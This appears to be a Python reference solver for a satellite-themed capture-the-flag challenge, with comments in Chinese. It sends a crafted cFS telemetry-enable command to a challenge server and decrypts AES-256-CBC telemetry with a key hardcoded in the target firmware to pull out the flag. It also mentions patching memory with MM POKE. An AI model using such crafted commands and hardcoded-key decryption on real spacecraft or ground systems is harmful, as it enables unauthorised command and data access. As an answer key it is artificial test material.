#!/usr/bin/env python3
"""参考解法：Bytes Away! (patch)

两种可解路径（本脚本用第二条，依赖最少）：
  1) 官方 solver 思路：MM POKE 改 PKTMGR_OutputTelemetry 指令 + 启用遥测；
  2) 地面站思路：KIT_TO ENABLE_TELEMETRY (fc 7) 打开下行；KIT_TO 循环把
     KitToFlagPkt(流号 0x0886) 放进遥测，遥测用 AES-256-CBC 加密，
     密钥是 osk_app_fw 里写死的 ASCII "0123...01"，每个数据报 = 16 字节 IV + 密文。
     解密后即可在遥测流中直接看到 flag（或对任意内存做 MM PEEK 读事件）。

用法：
  HS_HOST=119.45.187.186 HS_PORT=17222 HS_TOKEN=xxx python solve_ref.py
"""
import os
import re
import socket
import struct
import sys
import time

KEY = b"01234567890123456789012345678901"

# ENABLE_TELEMETRY：StreamId 0x1880, seq 0xC000, len 17, fc 7, checksum 0x9A, DestIp "127.0.0.1"
ENABLE_TLM = bytes.fromhex("1880C0000011079A3132372E302E302E3100000000000000")


# ----------------------------- 纯 Python AES-256-CBC -----------------------------
def _gmul(a: int, b: int) -> int:
    p = 0
    for _ in range(8):
        if b & 1:
            p ^= a
        hi = a & 0x80
        a = (a << 1) & 0xFF
        if hi:
            a ^= 0x1B
        b >>= 1
    return p


def _tables():
    exp = [0] * 512
    log = [0] * 256
    x = 1
    for i in range(255):
        exp[i] = x
        log[x] = i
        x = _gmul(x, 3)
    for i in range(255, 512):
        exp[i] = exp[i - 255]
    sbox = [0] * 256
    for i in range(256):
        inv = 0 if i == 0 else exp[255 - log[i]]
        s = inv
        for r in range(1, 5):
            s ^= ((inv << r) | (inv >> (8 - r))) & 0xFF
        sbox[i] = s ^ 0x63
    inv_sbox = [0] * 256
    for i, v in enumerate(sbox):
        inv_sbox[v] = i
    return sbox, inv_sbox


SBOX, INV_SBOX = _tables()
RCON = [0x00, 0x01, 0x02, 0x04, 0x08, 0x10, 0x20, 0x40, 0x80, 0x1B, 0x36]


def _expand_key(key: bytes):
    nk, nr = 8, 14
    w = [list(key[4 * i:4 * i + 4]) for i in range(nk)]
    for i in range(nk, 4 * (nr + 1)):
        t = w[i - 1][:]
        if i % nk == 0:
            t = t[1:] + t[:1]
            t = [SBOX[b] for b in t]
            t[0] ^= RCON[i // nk]
        elif i % nk == 4:
            t = [SBOX[b] for b in t]
        w.append([w[i - nk][j] ^ t[j] for j in range(4)])
    return [bytes(b for word in w[4 * r:4 * r + 4] for b in word) for r in range(nr + 1)]


_RKEYS = _expand_key(KEY)


def _decrypt_block(ct: bytes) -> bytes:
    st = list(ct)

    def ark(rk):
        for i in range(16):
            st[i] ^= rk[i]

    def inv_shift():
        old = st[:]
        for r in range(4):
            for c in range(4):
                st[r + 4 * c] = old[r + 4 * ((c - r) % 4)]

    def inv_sub():
        for i in range(16):
            st[i] = INV_SBOX[st[i]]

    def inv_mix():
        for c in range(4):
            s0, s1, s2, s3 = st[4 * c:4 * c + 4]
            st[4 * c + 0] = _gmul(s0, 14) ^ _gmul(s1, 11) ^ _gmul(s2, 13) ^ _gmul(s3, 9)
            st[4 * c + 1] = _gmul(s0, 9) ^ _gmul(s1, 14) ^ _gmul(s2, 11) ^ _gmul(s3, 13)
            st[4 * c + 2] = _gmul(s0, 13) ^ _gmul(s1, 9) ^ _gmul(s2, 14) ^ _gmul(s3, 11)
            st[4 * c + 3] = _gmul(s0, 11) ^ _gmul(s1, 13) ^ _gmul(s2, 9) ^ _gmul(s3, 14)

    ark(_RKEYS[14])
    for r in range(13, 0, -1):
        inv_shift()
        inv_sub()
        ark(_RKEYS[r])
        inv_mix()
    inv_shift()
    inv_sub()
    ark(_RKEYS[0])
    return bytes(st)


def aes_cbc_decrypt(iv: bytes, ct: bytes) -> bytes:
    prev = iv
    out = bytearray()
    for i in range(0, len(ct), 16):
        blk = ct[i:i + 16]
        dec = _decrypt_block(blk)
        out += bytes(a ^ b for a, b in zip(dec, prev))
        prev = blk
    return bytes(out)


def iter_packets(data: bytes):
    """从 TCP 字节流里切出 cFS 遥测数据报（16B IV + 若干 16B 密文块）并解密。

    不依赖 recv 边界：用解出的 CCSDS 包头(0x08 开头)+长度字段推断数据报长度，
    失配时后移 1 字节重新同步。
    """
    p = 0
    n = len(data)
    while p + 32 <= n:
        iv = data[p:p + 16]
        first = aes_cbc_decrypt(iv, data[p + 16:p + 32])
        if first[0] != 0x08:
            p += 1
            continue
        total = struct.unpack_from(">H", first, 4)[0] + 7
        padded = ((total + 15) // 16) * 16
        if padded < 16 or p + 16 + padded > n:
            p += 1
            continue
        pt = aes_cbc_decrypt(iv, data[p + 16:p + 16 + padded])
        pad = pt[-1]
        if not (1 <= pad <= 16) or pt[-pad:] != bytes([pad]) * pad:
            p += 1
            continue
        yield pt[:-pad]
        p += 16 + padded


def extract_flag(plaintext_packets) -> str:
    for pt in plaintext_packets:
        m = re.search(rb"SATCTF\{[0-9a-fA-F]+\}", pt)
        if m:
            return m.group(0).decode()
    return ""


def solve(host: str, port: int, token: str, timeout: float = 30.0) -> str:
    ticket = socket.create_connection((host, port), timeout=10)
    ticket.settimeout(1.0)
    target = None
    try:
        ticket.sendall(f"TEAM {token}\n".encode())
        buf = b""
        addr = None
        deadline = time.time() + timeout
        while time.time() < deadline:
            try:
                d = ticket.recv(4096)
                if not d:
                    break
                buf += d
            except socket.timeout:
                pass
            if addr is None:
                m = re.search(rb"tcp:([0-9.]+):(\d+)", buf)
                if m:
                    addr = (m.group(1).decode(), int(m.group(2)))
            if addr and b"OPERATIONAL" in buf:
                break
            if b"Error:" in buf:
                return ""
        if not addr:
            return ""
        target = socket.create_connection(addr, timeout=10)
        target.settimeout(0.5)
        target.sendall(ENABLE_TLM)
        data = b""
        end = time.time() + 12
        while time.time() < end:
            try:
                d = target.recv(65536)
                if not d:
                    break
                data += d
            except socket.timeout:
                pass
            flag = extract_flag(iter_packets(data))
            if flag:
                return flag
        return extract_flag(iter_packets(data))
    finally:
        try:
            ticket.close()
        except Exception:
            pass
        if target is not None:
            try:
                target.close()
            except Exception:
                pass


if __name__ == "__main__":
    host = os.getenv("HS_HOST", "119.45.187.186")
    port = int(os.getenv("HS_PORT", "17222"))
    token = os.getenv("HS_TOKEN", "")
    flag = solve(host, port, token)
    print("FLAG:", flag)
    sys.exit(0 if flag else 1)
